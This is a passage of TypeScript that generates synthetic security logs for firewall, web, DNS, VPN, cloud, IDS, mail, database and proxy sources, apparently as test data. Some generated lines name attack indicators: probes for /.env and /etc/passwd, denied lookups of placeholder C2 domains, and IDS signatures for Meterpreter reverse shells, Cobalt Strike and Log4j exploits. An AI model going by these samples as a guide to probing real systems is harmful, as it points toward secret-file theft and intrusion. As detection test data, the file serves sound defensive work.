    return `${t} ${h} action="${action}" conn_direction="${pick(["Outgoing","Incoming","Internal","VPN"])}" src="${ip()}" dst="${ip()}" s_port="${port()}" service="${pick([80,443,22,25,53,3389,8080,8443])}" proto="${pick(["tcp","udp","icmp"])}" rule_name="Policy_${rand(1,100)}" rule_uid="{${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}}" layer_name="${pick(["Network","Application","HTTPS Inspection"])}" blade="${pick(["Firewall","Application Control","URL Filtering","IPS"])}" origin="${h}" product="VPN-1 & FireWall-1" inzone="${pick(["External","Internal","DMZ"])}" outzone="${pick(["Internal","External","DMZ"])}" bytes=${rand(100,9999999)} xlatesrc="${ip()}" xlatedst="${ip()}"`;
  },

  "f5:bigip:ltm:access": () => {
    const t = ts(); const h = pick(["f5-bigip-01","f5-bigip-02"]);
    const vs = pick(["/Common/vs_web_443","/Common/vs_api_8443","/Common/vs_app_80","/Common/vs_mgmt_443"]);
    const pool = pick(["/Common/pool_web","/Common/pool_api","/Common/pool_app"]);
    return `${t} ${h} tmm${rand(0,7)}: Rule ${pick(["/Common/irule_xff","/Common/irule_redirect","/Common/irule_rewrite"])}: ${pick(["HTTP_REQUEST","HTTP_RESPONSE","CLIENT_ACCEPTED","SERVER_CONNECTED"])} [${ip()}:${port()} -> ${ip()}:${pick([80,443,8080,8443])}] VS: ${vs} Pool: ${pool} Node: ${iip()}:${pick([8080,8443,3000,5000])} ${pick(["request","response"])} method: ${pick(["GET","POST","PUT","DELETE"])} uri: ${uri()} status: ${pick([200,200,201,301,302,400,401,403,404,500])} bytes: ${rand(200,999999)}`;
  },


  // ── Web ───────────────────────────────────────────────────────────────────────
  "access_combined": () => {
    const now = new Date();
    const dateStr = `${String(now.getDate()).padStart(2,"0")}/${["Jan","Feb","Mar","Apr","May","Jun","Jul","Aug","Sep","Oct","Nov","Dec"][now.getMonth()]}/${now.getFullYear()}:${String(now.getHours()).padStart(2,"0")}:${String(now.getMinutes()).padStart(2,"0")}:${String(now.getSeconds()).padStart(2,"0")} ${tzOffset()}`;
    const method = pick(["GET","GET","GET","POST","PUT","DELETE","OPTIONS"]);
    const status = pick([200,200,200,201,301,302,304,400,401,403,404,404,500,503]);
    const bytes = status===304?0:(status>=500?rand(500,5000):(status>=400?rand(200,2000):rand(1000,999999)));
    const ref = Math.random()<0.4?`https://${domain()}${uri()}`:`-`;
    return `${ip()} - ${Math.random()<0.3?user():"-"} [${dateStr}] "${method} ${uri()} HTTP/${pick(["1.1","1.1","2.0"])}" ${status} ${bytes} "${ref}" "${ua()}"`;
  },

  "nginx:plus:kv": () => {
    const t = ts(); const method = pick(["GET","GET","POST","PUT","DELETE"]);
    const status = pick([200,200,200,201,204,301,302,400,401,403,404,500,502,503]);
    const rt = (Math.random()*3).toFixed(3); const urt = (parseFloat(rt)-Math.random()*0.1).toFixed(3);
    return `ts="${t}" server="${pick(LINUX_HOSTS)}" request_id="${hex(32)}" request_method="${method}" request_uri="${uri()}" server_protocol="HTTP/${pick(["1.1","2.0"])}" status="${status}" bytes_sent="${rand(200,999999)}" body_bytes_sent="${rand(100,999999)}" request_length="${rand(100,9999)}" request_time="${rt}" upstream_connect_time="${(Math.random()*0.05).toFixed(3)}" upstream_header_time="${(Math.random()*0.5).toFixed(3)}" upstream_response_time="${urt}" upstream_addr="${iip()}:${pick([8080,3000,5000,8443])}" upstream_status="${status}" remote_addr="${ip()}" http_x_forwarded_for="${ip()}" http_referer="${Math.random()<0.4?`https://${domain()}${uri()}`:`-`}" http_user_agent="${ua()}" ssl_protocol="${pick(["TLSv1.2","TLSv1.3","TLSv1.3"])}" ssl_cipher="${pick(["ECDHE-RSA-AES256-GCM-SHA384","ECDHE-RSA-CHACHA20-POLY1305","TLS_AES_256_GCM_SHA384"])}"`;
  },

  "apache:error": () => {
    const t = ts();
    const level = pick(["error","warn","notice","error","crit"]);
    const msgs = [
      `File does not exist: /var/www/html${pick(["/.env","/.git/config","/config.php","/wp-config.php","/admin"])}`,
      `script '/var/www/html/xmlrpc.php' not found or unable to stat`,
      `SSL Library Error: ${rand(336027804,336077907)} error:${hex(8)}:SSL routines:ssl3_read_bytes:tlsv1 alert protocol version`,
      `mod_security: Access denied with code 403 (phase 2). Matched phrase "etc/passwd" at REQUEST_URI. [severity "CRITICAL"] [tag "OWASP_CRS/WEB_ATTACK/LFI"]`,
      `PHP Fatal error:  Uncaught Error: Call to undefined method Database::${pick(["connect","query","fetch_all","prepare"])}() in /var/www/html/lib/db.php:${rand(10,300)}`,
      `suexec failure: could not open log file`, `client denied by server configuration: /var/www/html/admin`,
      `(111)Connection refused: AH00957: ${pick(["HTTP","HTTPS","proxy"])}:  attempt to connect to ${iip()}:${pick([8080,8443,3000,5000])} (${pick(LINUX_HOSTS)}) failed`,
    ];
    return `[${t}] [${level}] [pid ${rand(1000,65534)}:tid ${rand(100000000,999999999)}] [client ${ip()}:${port()}] ${pick(msgs)}`;
  },

  // ── DNS ───────────────────────────────────────────────────────────────────────
  "named": () => {
    const t = ts(); const h = pick(LINUX_HOSTS);
    const qtype = pick(["A","AAAA","MX","TXT","CNAME","SOA","PTR","NS","SRV"]);
    const variant = pick(["query","query_err","update","notify","xfer","dnssec"]);
    if (variant==="query")     return `${t} ${h} named[${rand(1000,65534)}]: client @0x${hex(12)} ${ip()}#${port()} (${domain()}): query: ${domain()} IN ${qtype} +${pick(["E",""])}`+`${pick(["D",""])}C (${iip()})`;
    if (variant==="query_err") return `${t} ${h} named[${rand(1000,65534)}]: client ${eip()}#${port()}: query (cache) '${pick(["malware-c2.net","update-cdn.xyz","beacon.evil.com"])}/A/IN' denied`;
    if (variant==="update")    return `${t} ${h} named[${rand(1000,65534)}]: client ${iip()}#${port()}: signer "${pick(["rndc-key","ddns-key"])}": update '${pick(["corp.local","internal.company.com"])}/IN' denied`;
    return `${t} ${h} named[${rand(1000,65534)}]: zone ${pick(["corp.local","company.com","internal.company.com"])}/IN: loaded serial ${rand(2024010100,2026031599)}`;
  },

  "microsoft:dns": () => {
    const t = ts(); const h = pick(WIN_HOSTS);
    const rcode = pick([0,0,0,0,2,3,5]);
    const rcodes: Record<number,string> = {0:"NOERROR",2:"SERVFAIL",3:"NXDOMAIN",5:"REFUSED"};
    return `${t} ${h} DNS-Server ${rand(100,999)} PACKET  ${rand(1,9999)}  UDP Rcv ${ip()} ${rand(1,65535).toString(16).padStart(4,"0")} Q  [${rand(0,1)} D ${rand(0,1)} A ${rand(0,1)}] ${pick(["A ","AAAA","MX  ","TXT ","CNAME"])} ${domain()} -> ${rcodes[rcode]||"NOERROR"} ${pick(["1.1.1.1","8.8.8.8","8.8.4.4",iip(),""])}`;
  },

  // ── VPN ───────────────────────────────────────────────────────────────────────
  "cisco:asa:vpn": () => {
    const t = ts(); const h = pick(["vpn-gw-01","fw-ext-01"]);
    const msgid = pick([722051,722028,722037,113019,716038,716039,723012,734003]);
    const u = user(); const src = eip();
    if (msgid===722051) return `${t} ${h} %ASA-6-722051: Group <${pick(["VPN_Users","Contractors","Remote_Access"])}> User <${u}> IP <${src}> IPv4 Address <${iip()}> IPv6 address <::> assigned to session`;
    if (msgid===722028) return `${t} ${h} %ASA-6-722028: Group <${pick(["VPN_Users","Contractors"])}> User <${u}> IP <${src}> Compression ${pick(["LZS","None"])} algorithm ${pick(["enabled","disabled"])} for the ${pick(["incoming","outgoing"])} channel`;
    if (msgid===113019) return `${t} ${h} %ASA-6-113019: Group = ${pick(["VPN_Users","SSL_VPN"])}, Username = ${u}, IP = ${src}, Session disconnected. Session Type: ${pick(["SSL","IPsec"])}, Duration: ${rand(0,23)}h:${rand(0,59)}m:${rand(0,59)}s, Bytes xmt: ${rand(10000,9999999)}, Bytes rcv: ${rand(10000,9999999)}, Reason: ${pick(["User Requested","Idle Timeout","Max Time Exceeded","Lost Service"])}`;
    if (msgid===716038) return `${t} ${h} %ASA-6-716038: Group <${pick(["VPN_Users","Contractors"])}> User <${u}> IP <${src}> Authentication: successful, Session Type: ${pick(["WebVPN","AnyConnect-Parent","IPsec"])}`;
    return `${t} ${h} %ASA-${rand(4,7)}-${msgid}: Group <VPN_Users> User <${u}> IP <${src}> ${pick(["AnyConnect parent tunnel connected","WebVPN session disconnected","Authentication failed","Re-authentication timed out"])}.`;
  },

  "pan:globalprotect": () => {
    const t = ts(); const u = user();
    const event = pick(["gateway-connected","gateway-disconnected","satellite-connected","hip-report","auth-failure","pre-logon"]);
    const reason = pick(["User requested disconnect","HIP check failed","Authentication timeout","Network change","Idle timeout",""]);
    return JSON.stringify({
      time_generated: t, vsys: "vsys1", eventid: event, stage: pick(["connected","disconnected","connected","tunnel-connected"]),
      auth_method: pick(["SAML","LDAP","certificate","Kerberos"]),
      tunnel_type: pick(["IPSec","SSL"]),
      srcuser: `CORP\\${u}`, machine: `${pick(WIN_HOSTS)}-${rand(1,99)}`,
      public_ip: eip(), private_ip: iip(), client_ver: `${rand(5,6)}.${rand(0,3)}.${rand(0,9)}-${rand(1,9)}`,
      os: pick(["Windows 11","Windows 10","macOS 14.2","Ubuntu 22.04"]),
      reason: reason, duration: rand(0,86400), bytes_sent: rand(1000,9999999), bytes_rcvd: rand(1000,9999999),
      login_duration: rand(60,3600),
    });
  },

  // ── Cloud ─────────────────────────────────────────────────────────────────────
  "aws:cloudtrail": () => {
    const svc = pick(["ec2.amazonaws.com","s3.amazonaws.com","iam.amazonaws.com","lambda.amazonaws.com","sts.amazonaws.com","kms.amazonaws.com","secretsmanager.amazonaws.com","rds.amazonaws.com","cloudtrail.amazonaws.com"]);
    const actions: Record<string,string[]> = {
      "ec2.amazonaws.com":              ["DescribeInstances","RunInstances","TerminateInstances","StopInstances","CreateSecurityGroup","AuthorizeSecurityGroupIngress","DescribeSecurityGroups","CreateKeyPair","DescribeSnapshots"],
      "s3.amazonaws.com":               ["GetObject","PutObject","DeleteObject","ListBucket","CreateBucket","DeleteBucket","PutBucketPolicy","GetBucketAcl","PutBucketPublicAccessBlock"],
      "iam.amazonaws.com":              ["CreateUser","DeleteUser","AttachUserPolicy","DetachUserPolicy","CreateAccessKey","DeleteAccessKey","CreateRole","AttachRolePolicy","CreatePolicy","ListUsers","GetUser"],
      "lambda.amazonaws.com":           ["InvokeFunction","CreateFunction","UpdateFunctionCode","UpdateFunctionConfiguration","GetFunction","ListFunctions"],
      "sts.amazonaws.com":              ["AssumeRole","AssumeRoleWithSAML","AssumeRoleWithWebIdentity","GetCallerIdentity","GetSessionToken"],
      "kms.amazonaws.com":              ["Decrypt","Encrypt","GenerateDataKey","DescribeKey","CreateKey","ScheduleKeyDeletion"],
      "secretsmanager.amazonaws.com":   ["GetSecretValue","CreateSecret","PutSecretValue","DeleteSecret","ListSecrets","DescribeSecret"],
      "rds.amazonaws.com":              ["CreateDBInstance","DescribeDBInstances","ModifyDBInstance","DeleteDBInstance","CreateDBSnapshot"],
      "cloudtrail.amazonaws.com":       ["LookupEvents","DescribeTrails","GetTrailStatus","StopLogging","DeleteTrail"],
    };
    const action = pick(actions[svc]||["DescribeInstances"]);
    const idType = pick(["IAMUser","AssumedRole","AssumedRole","Root","AWSService"]);
    const u = user(); const region = pick(AWS_REGIONS);
    const hasError = Math.random()<0.15;
    const errorCode = pick(["AccessDenied","NoSuchBucket","InvalidClientTokenId","UnauthorizedOperation","ResourceNotFoundException"]);
    const acct = AWS_ACCT();
    return JSON.stringify({
      eventVersion: "1.09", userIdentity: {
        type: idType, principalId: idType==="Root"?acct:`${acct}:${u}`,
        arn: idType==="IAMUser"?`arn:aws:iam::${acct}:user/${u}`:`arn:aws:sts::${acct}:assumed-role/${pick(["EC2-Role","Lambda-Role","ECS-TaskRole","Admin-Role"])}/${u}`,
        accountId: acct, accessKeyId: `AKIA${hex(16).toUpperCase()}`,
        userName: idType==="IAMUser"?u:undefined,
        sessionContext: idType==="AssumedRole"?{sessionIssuer:{type:"Role",principalId:`${acct}:${u}`,arn:`arn:aws:iam::${acct}:role/${pick(["EC2-Role","Lambda-Role","Admin"])}`,accountId:acct,userName:u},webIdFederationData:{},attributes:{mfaAuthenticated:pick(["true","false"]),creationDate:ms()}}:undefined,
      },
      eventTime: ms(), eventSource: svc, eventName: action,
      awsRegion: region, sourceIPAddress: ip(),
      userAgent: pick(["aws-cli/2.15.0 Python/3.11.5","Boto3/1.34.0 Python/3.11.0","console.amazonaws.com","cloudformation.amazonaws.com",ua()]),
      requestParameters: action.includes("Bucket")?{bucketName:`company-${pick(["logs","backups","assets","data"])}-${rand(1,9)}`}:action.includes("Instance")?{instanceId:`i-${hex(17)}`}:action.includes("User")?{userName:u}:{},
      responseElements: hasError?null:{},
      requestID: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      eventID: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      readOnly: !action.startsWith("Create")&&!action.startsWith("Put")&&!action.startsWith("Delete")&&!action.startsWith("Run"),
      errorCode: hasError?errorCode:undefined, errorMessage: hasError?`User: arn:aws:iam::${acct}:user/${u} is not authorized to perform: ${svc.split(".")[0]}:${action} on resource`:undefined,
      managementEvent: true, recipientAccountId: acct,
    });
  },

  "google:gcp:audit": () => {
    const svc = pick(["storage.googleapis.com","compute.googleapis.com","iam.googleapis.com","container.googleapis.com","cloudkms.googleapis.com","secretmanager.googleapis.com"]);
    const methods: Record<string,string[]> = {
      "storage.googleapis.com":       ["storage.objects.create","storage.objects.get","storage.objects.delete","storage.buckets.create","storage.buckets.getIamPolicy","storage.buckets.setIamPolicy"],
      "compute.googleapis.com":       ["compute.instances.start","compute.instances.stop","compute.instances.delete","compute.firewalls.insert","compute.firewalls.delete","compute.networks.insert"],
      "iam.googleapis.com":           ["iam.serviceAccounts.create","iam.serviceAccounts.delete","iam.serviceAccountKeys.create","SetIamPolicy","google.iam.admin.v1.CreateRole"],
      "container.googleapis.com":     ["container.clusters.create","container.clusters.delete","container.clusters.update","container.nodeGroups.create"],
      "cloudkms.googleapis.com":      ["cloudkms.cryptoKeyVersions.destroyScheduled","cloudkms.keyRings.create","cloudkms.cryptoKeys.create","Decrypt","Encrypt"],
      "secretmanager.googleapis.com": ["google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion","CreateSecret","AddSecretVersion","DeleteSecret"],
    };
    const method = pick(methods[svc]||["storage.objects.get"]);
    const project = `my-project-${rand(100000,999999)}`;
    const u = user();
    return JSON.stringify({
      insertId: hex(20), logName: `projects/${project}/logs/cloudaudit.googleapis.com%2Factivity`,
      timestamp: ms(), severity: pick(["INFO","INFO","INFO","WARNING","ERROR"]),
      resource: { type: svc.includes("compute")?"gce_instance":svc.includes("container")?"gke_cluster":"global", labels: { project_id: project } },
      protoPayload: {
        "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
        serviceName: svc, methodName: method,
        resourceName: svc.includes("storage")?`projects/_/buckets/company-${pick(["assets","logs","backups"])}-${rand(1,9)}/objects/${hex(8)}`:svc.includes("compute")?`projects/${project}/zones/${pick(["us-central1-a","us-east1-b","europe-west1-c"])}/instances/instance-${rand(1,999)}`:`projects/${project}`,
        authenticationInfo: { principalEmail: `${u}@company.com`, serviceAccountDelegationInfo: [] },
        requestMetadata: { callerIp: ip(), callerSuppliedUserAgent: pick([ua(),"google-cloud-sdk/460.0.0","Terraform/1.7.0 terraform-provider-google/5.10.0"]) },
        status: { code: pick([0,0,0,7,16]), message: pick(["","","","PERMISSION_DENIED","UNAUTHENTICATED"]) },
        request: { "@type": `type.googleapis.com/google.${svc.split(".")[0]}.v1.${method.split(".").pop()?.split("/")[0]||"Request"}Request` },
      },
      operation: { id: hex(20), producer: svc, first: true, last: true },
    });
  },

  // ── IDS ───────────────────────────────────────────────────────────────────────
  "suricata": () => {
    const event_type = pick(["alert","alert","flow","dns","http","tls","fileinfo"]);
    const src = ip(); const dst = ip(); const dport = pick([80,443,22,53,3389,445,8080,4444,9001]);
    const base = { timestamp: ms(), flow_id: rand(1000000000,9999999999), in_iface: pick(["eth0","eth1","ens3"]), event_type, src_ip: src, src_port: port(), dest_ip: dst, dest_port: dport, proto: pick(["TCP","UDP","ICMP"]) };
    if (event_type==="alert") {
      const sigs = ["ET MALWARE Win32/CobaltStrike Beacon Observed","ET TROJAN Metasploit Meterpreter Reverse Shell","ET SCAN Nmap SYN Scan Detection","ET WEB_SERVER SQL Injection Attempt","ET POLICY SMB2 NT Create AndX Request","ET EXPLOIT Apache Log4j RCE Attempt (CVE-2021-44228)","ET TROJAN Win32/TrickBot Activity","ET MALWARE Emotet Related C&C Activity","GPL ATTACK_RESPONSE id check returned root","ET CURRENT_EVENTS Possible SUNBURST Related Beacon"];
      return JSON.stringify({...base, alert: { action: pick(["allowed","blocked","blocked"]), gid: 1, signature_id: rand(2000000,2099999), rev: rand(1,20), signature: pick(sigs), category: pick(["Malware Command and Control Activity","Attempted Information Leak","Network Trojan","Attempted User Privilege Gain","Potentially Bad Traffic"]), severity: rand(1,4), metadata: { affected_product: ["Windows_XP_Vista_7_8_10_Server_32_64_Bit"] } }, payload: hex(64), payload_printable: "...", stream: rand(0,1), packet: hex(128), flow: { pkts_toserver: rand(1,99), pkts_toclient: rand(1,99), bytes_toserver: rand(100,99999), bytes_toclient: rand(100,99999), start: ms(), end: ms(), age: rand(1,3600), state: pick(["established","closed","fin_wait"]) } });
    }
    if (event_type==="dns") return JSON.stringify({...base, dns: { type: pick(["query","answer"]), id: rand(1,65535), rrname: domain(), rrtype: pick(["A","AAAA","MX","TXT","CNAME"]), tx_id: rand(1,999), ttl: rand(60,86400), rdata: ip(), rcode: pick(["NOERROR","NXDOMAIN","SERVFAIL"]) } });
    if (event_type==="http") return JSON.stringify({...base, http: { hostname: domain(), url: uri(), http_user_agent: ua(), http_method: pick(["GET","POST","PUT"]), protocol: "HTTP/1.1", status: pick([200,301,403,404,500]), length: rand(100,99999), request_headers: [{name:"Host",value:domain()},{name:"User-Agent",value:ua()}] } });
    if (event_type==="tls") return JSON.stringify({...base, tls: { subject: `CN=${domain()}`, issuerdn: pick(["C=US, O=DigiCert Inc, CN=DigiCert SHA2 Secure Server CA","C=US, O=Let's Encrypt, CN=R3"]), serial: hex(16).toUpperCase(), fingerprint: [...Array(20)].map(()=>hex(2)).join(":"), sni: domain(), version: pick(["TLS 1.2","TLS 1.3"]), notbefore: "2024-01-01T00:00:00", notafter: "2025-01-01T00:00:00", ja3: { hash: hex(32), string: `771,49200-49196-49192-49188,0-23-65281` }, ja3s: { hash: hex(32) } } });
    return JSON.stringify({...base, flow: { pkts_toserver: rand(1,9999), pkts_toclient: rand(1,9999), bytes_toserver: rand(1000,9999999), bytes_toclient: rand(1000,9999999), start: ms(), end: ms(), age: rand(1,3600), state: pick(["established","closed","new"]), reason: pick(["timeout","forced","shutdown"]) } });
  },

  // ── Email ─────────────────────────────────────────────────────────────────────
  "postfix:syslog": () => {
    const h = pick(["mail-01","mail-02"]); const t = ts(); const qid = hex(10).toUpperCase();
    const variant = pick(["received","sent","bounce","deferred","reject","smtpd_connect","smtpd_login"]);
    if (variant==="received")       return `${t} ${h} postfix/smtpd[${rand(1000,65534)}]: ${qid}: client=${pick(["mail.gmail.com","mail.company.com","out.outlook.com"])}[${eip()}], sasl_method=${pick(["PLAIN","LOGIN","GSSAPI"])}, sasl_username=${user()}`;
    if (variant==="sent")           return `${t} ${h} postfix/smtp[${rand(1000,65534)}]: ${qid}: to=<${user()}@${pick(["gmail.com","company.com","outlook.com"])}>, relay=${pick(["gmail-smtp-in.l.google.com","mail.company.com","smtp.office365.com"])}[${eip()}]:25, delay=${rand(0,9)}.${rand(0,9)}, delays=${rand(0,3)}/${rand(0,2)}/${rand(0,2)}/${rand(0,3)}, dsn=2.0.0, status=sent (250 2.0.0 OK  ${Date.now()} ${hex(20)}-${hex(6)}.${rand(0,9)} - gsmtp)`;
    if (variant==="bounce")         return `${t} ${h} postfix/bounce[${rand(1000,65534)}]: ${qid}: sender non-delivery notification: ${hex(10).toUpperCase()}`;
    if (variant==="deferred")       return `${t} ${h} postfix/smtp[${rand(1000,65534)}]: ${qid}: to=<${user()}@${domain()}>, relay=none, delay=${rand(100,9999)}, delays=${rand(0,9)}/${rand(0,9)}/${rand(0,9)}/${rand(0,9)}, dsn=4.4.${rand(1,3)}, status=deferred (${pick(["connect to mx.domain.com: Connection timed out","Host or domain name not found","Connection refused"])})`;
    if (variant==="reject")         return `${t} ${h} postfix/smtpd[${rand(1000,65534)}]: NOQUEUE: reject: RCPT from ${eip()}[${eip()}]: 550 5.1.1 <${user()}@${domain()}>: Recipient address rejected: ${pick(["User unknown in virtual mailbox table","unverified address: Address lookup failure","greylisted"])};  from=<${user()}@${domain()}> to=<${user()}@company.com>`;
    if (variant==="smtpd_login")    return `${t} ${h} postfix/smtpd[${rand(1000,65534)}]: ${qid}: client=${eip()}[${eip()}], sasl_method=PLAIN, sasl_username=${user()}@company.com`;
    return `${t} ${h} postfix/smtpd[${rand(1000,65534)}]: connect from ${pick(["unknown","mail.sender.com"])}[${eip()}]`;
  },

  // ── O365 ──────────────────────────────────────────────────────────────────────
  "o365:management:activity": () => {
    const op = pick(["UserLoggedIn","FileDownloaded","FilePreviewed","FileUploaded","FileDeleted","MailboxLogin","TeamsMeetingCreated","Set-Mailbox","Set-TransportRule","Add member to role","Remove member from role","FileModified","SharingSet","AnonymousLinkCreated"]);
    const wl = pick(["Exchange","SharePoint","Teams","AzureActiveDirectory","OneDrive"]);
    const u = user(); const srcIp = ip();
    const hasError = Math.random()<0.15;
    return JSON.stringify({
      CreationTime: ms(), Id: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      Operation: op, OrganizationId: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      RecordType: rand(1,50), ResultStatus: hasError?pick(["Failure","Failed"]):pick(["Success","Succeeded","PartiallySucceeded"]),
      UserKey: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      UserType: rand(0,5), Version: 1, Workload: wl,
      ClientIP: srcIp, UserId: `${u}@company.onmicrosoft.com`,
      UserAgent: ua(), AffectedItems: op.includes("File")?[{Id:`${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,Name:`${pick(["Q4_Report","Budget_2024","HR_Data","Salaries","Customer_List"])}.${pick(["xlsx","docx","pdf","csv"])}`,ItemType:"File",SiteUrl:`https://company.sharepoint.com/sites/${pick(["Finance","HR","Engineering","Sales"])}`}]:[],
      DeviceProperties: [{Name:"OS",Value:pick(["Windows 10","Windows 11","macOS 14.2"])},{Name:"BrowserType",Value:pick(["Chrome","Firefox","Edge","Safari"])}],
    });
  },

  "azure:aad:signin": () => {
    const u = user(); const hasError = Math.random()<0.25;
    const errorCodes: Record<number,string> = {0:"Success",50058:"A silent sign-in request was sent but no user is signed in",50076:"Due to a configuration change made by your administrator, or because you moved to a new location, you must use multi-factor authentication",70011:"The scope requested by the application is invalid",65001:"The user or administrator has not consented to use the application",50126:"Invalid username or password",53003:"Access has been blocked by Conditional Access policies",50074:"Strong Authentication is required"};
    const code = hasError?pick([50058,50076,53003,50126,65001,50074]):0;
    return JSON.stringify({
      time: ms(), resourceId: `/tenants/${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}/providers/Microsoft.aadiam`,
      operationName: "Sign-in activity", operationVersion: "1.0",
      category: "SignInLogs", tenantId: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      resultType: String(code), resultDescription: errorCodes[code]||"Unknown",
      durationMs: rand(50,5000), callerIpAddress: ip(),
      correlationId: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      properties: {
        id: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
        createdDateTime: ms(), userDisplayName: u, userPrincipalName: `${u}@company.com`,
        userId: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
        appId: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
        appDisplayName: pick(["Microsoft Office","Azure Portal","Microsoft Teams","Outlook Mobile","Visual Studio Code","Azure PowerShell"]),
        ipAddress: ip(), clientAppUsed: pick(["Browser","Mobile Apps and Desktop clients","Exchange ActiveSync","Other clients"]),
        userAgent: ua(), correlationId: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
        conditionalAccessStatus: pick(["success","success","success","failure","notApplied"]),
        appliedConditionalAccessPolicies: [{ id: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`, displayName: `Require MFA for ${pick(["Admins","All Users","External Access"])}`, result: pick(["success","failure","notApplied"]) }],
        authenticationDetails: [{ authenticationStepDateTime: ms(), authenticationMethod: pick(["Password","Windows Hello for Business","FIDO2 security key","Microsoft Authenticator app","SMS"]), authenticationStepResultDetail: pick(["Successfully authenticated","MFA completed in Azure AD","MFA denied; user declined the authentication","Password spray"]) }],
        status: { errorCode: code, failureReason: errorCodes[code]||"" },
        deviceDetail: { deviceId: hex(36), displayName: pick(WIN_HOSTS), operatingSystem: pick(["Windows 10","Windows 11","macOS 14","iOS 17.2"]), browser: pick(["Chrome 120.0.0","Edge 120.0.0","Firefox 121.0","Safari 17.2"]), isCompliant: pick([true,false,true]), isManagedDevice: pick([true,false]) },
        location: { city: pick(["Shanghai","Beijing","New York","London","Singapore","Tokyo"]), state: pick(["Shanghai","Beijing","New York","London","Singapore","Tokyo"]), countryOrRegion: pick(["CN","US","GB","DE","SG","JP"]), geoCoordinates: { latitude: rand(-90,90), longitude: rand(-180,180) } },
        riskDetail: pick(["none","none","none","userPassedMFADrivenByRiskBasedPolicy","adminConfirmedSigninCompromised"]),
        riskLevelAggregated: pick(["none","none","none","low","medium","high"]),
        riskLevelDuringSignIn: pick(["none","none","low","medium"]),
      },
    });
  },

  // ── Database ──────────────────────────────────────────────────────────────────
  "mysql:generalquery": () => {
    const t = ts(); const tid = rand(1,9999);
    const cmd = pick(["Query","Query","Query","Connect","Quit","Init DB","Change user"]);
    const queries = [
      `SELECT u.id, u.email, u.created_at FROM users u WHERE u.active=1 AND u.last_login > '${t.split(" ")[0]}' LIMIT 100`,
      `UPDATE sessions SET last_active=NOW(), ip_address='${ip()}' WHERE session_id='${hex(32)}'`,
      `INSERT INTO audit_log (user_id, action, resource, ip, created_at) VALUES (${rand(1,9999)}, '${pick(["login","logout","view","edit","delete","export"])}', '${pick(["users","orders","reports","settings"])}', '${ip()}', NOW())`,
      `DELETE FROM temp_tokens WHERE expires_at < NOW() - INTERVAL 24 HOUR`,
      `SELECT COUNT(*) as total, status FROM orders WHERE created_at >= '${t.split(" ")[0]}' GROUP BY status`,
      `EXPLAIN SELECT p.*, c.name as category FROM products p JOIN categories c ON p.category_id=c.id WHERE p.price > ${rand(10,9999)}`,
      `SHOW PROCESSLIST`,`SHOW STATUS LIKE 'Threads_connected'`,`SET GLOBAL slow_query_log=ON`,
      `SELECT @@version, @@hostname, @@datadir`,
    ];
    return `${t}\t${tid} ${cmd}\t${pick(queries)}`;
  },

  "postgresql": () => {
    const t = ts(); const pid = rand(1000,65534);
    const db = pick(["app_db","analytics","reporting","auth_service","inventory"]);
    const level = pick(["LOG","WARNING","ERROR","FATAL","LOG","LOG"]);
    const msgs = [
      `duration: ${rand(1,9999)}.${rand(0,999)} ms  statement: SELECT u.*, r.name as role FROM users u LEFT JOIN roles r ON u.role_id=r.id WHERE u.id=$1`,
      `connection received: host=${ip()} port=${port()} user=${user()} database=${db} SSL=on`,
      `checkpoint complete: wrote ${rand(100,9999)} buffers (${rand(0,99)}.${rand(0,9)}%); ${rand(0,9)} WAL file(s) added, ${rand(0,9)} removed, ${rand(0,9)} recycled`,
      `autovacuum: processed ${rand(1,100)} tables, ${rand(1000,999999)} tuples`,
      `password authentication failed for user "${user()}"`,
      `too many connections for role "${user()}"`,
      `deadlock detected: Process ${pid} waits for ShareLock on transaction ${rand(1000000,9999999)}`,
      `slow query: ${rand(1000,99999)} ms select * from events where created_at > now() - interval '1 hour'`,
      `WAL sender process (PID ${pid}) exited with exit code 1`,
      `replication slot "${pick(["replica_slot_1","analytics_slot","backup_slot"])}" has accumulated ${rand(100,9999)} MB of WAL that may be needed`,
    ];
    return `${t.split(" ")[0]} ${t.split(" ")[1]} ${pick(["UTC","CST"])} [${pid}] ${user()}@${db} ${level}:  ${pick(msgs)}`;
  },

  // ── Proxy ─────────────────────────────────────────────────────────────────────
  "squid": () => {
    const epoch = (Date.now()/1000|0);
    const elapsed = rand(1,9999); const src = iip();
    const result = pick(["TCP_HIT","TCP_MISS","TCP_MISS","TCP_DENIED","TCP_TUNNEL","TCP_REFRESH_HIT","TCP_MEM_HIT","TCP_NEGATIVE_HIT"]);
    const status = result==="TCP_DENIED"?403:(result.includes("HIT")?pick([200,304]):pick([200,200,301,302,404]));
    const method = result==="TCP_TUNNEL"?"CONNECT":pick(["GET","GET","POST","PUT"]);
    const targetDomain = domain();
    const targetUri = method==="CONNECT"?`${targetDomain}:443`:`http${pick(["s","",""])}://${targetDomain}${uri()}`;
    const bytes = rand(500,9999999);
    return `${epoch}.${rand(100,999)}      ${elapsed} ${src} ${result}/${status} ${bytes} ${method} ${targetUri} ${pick(["-",user()])} ${pick(["DIRECT","PARENT","HIER_DIRECT"])}/${pick([eip(),"-"])} ${pick(["text/html","application/json","image/png","application/javascript","application/octet-stream","-"])}`;
  },

  "zscalernss-web": () => {
    const t = ts(); const u = user(); const src = iip(); const dst = eip();
    const action = pick(["Allow","Allow","Allow","Block","Caution"]);
